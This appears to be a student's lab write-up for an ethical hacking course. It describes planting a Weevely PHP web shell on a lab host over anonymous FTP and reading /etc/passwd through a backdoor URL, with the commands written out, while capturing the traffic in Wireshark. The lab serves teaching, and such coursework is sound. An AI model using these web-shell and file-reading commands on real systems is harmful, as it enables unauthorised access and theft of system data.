# Deliverables
Deliverable 1:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/15af8522-ad10-4e10-8958-d14d84d507a3)

Deliverable 2:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/5efd2655-f46f-4af5-aee3-a9a351f1d8fc)

Deliverable 3:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/db151fbd-e373-4588-959b-7c50887d2134)

# Steps

For the first step we had to look back in our notes to when we first used a backdoor to get onto pippin. Once we found the correct command we started up a Wireshark capture and we ran the command it through the web and got this output.
* http://10.0.5.25/upload/MaxwellBerry-backdoor.php?cmd=cat+/etc/passwd

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/c60c4cc3-c7ce-457a-80e0-3ff7b1a989db)

After this we took a look at Weevely, after we got a good understanding of what we needed to do with Weevely, we generated a new agent using the following command.

* weevely generate (Password) (Output File) 
* weevely generate B@seb@ll2o2o! ./maxwell_weevely.php (Example)

After this was complete we had to put the Weevely Agent into the Pippin computer using our known ftp connection. The commands used were

* ftp 10.0.5.25
* anonymous (username) (There is no password just hit enter)
* put ./maxwell_weevely.php

After the PHP file has successfully been put on pippin we had to run the command

* weevely http://10.0.5.25/upload/maxwell_weevely2.php B@seb@ll2o2o!

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/76b2f05e-de93-44be-b673-f4da64961ed6)

Once this step has been completed we moved onto the last portion of the lab which is to run a cat /etc/passwd on the weevely connection you have made and take a wireshark capture of the entire connection.

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/90af48e6-6fa1-421b-a1db-b391e529a247)

# Reflection

I didn't have much trouble with this lab at all, the only parts that tripped me up were using a certain password during the initial weevely connection and then sorting the packets in wireshark. Overall this was a pretty good lab and we learned a lot about weevely and backdoors.
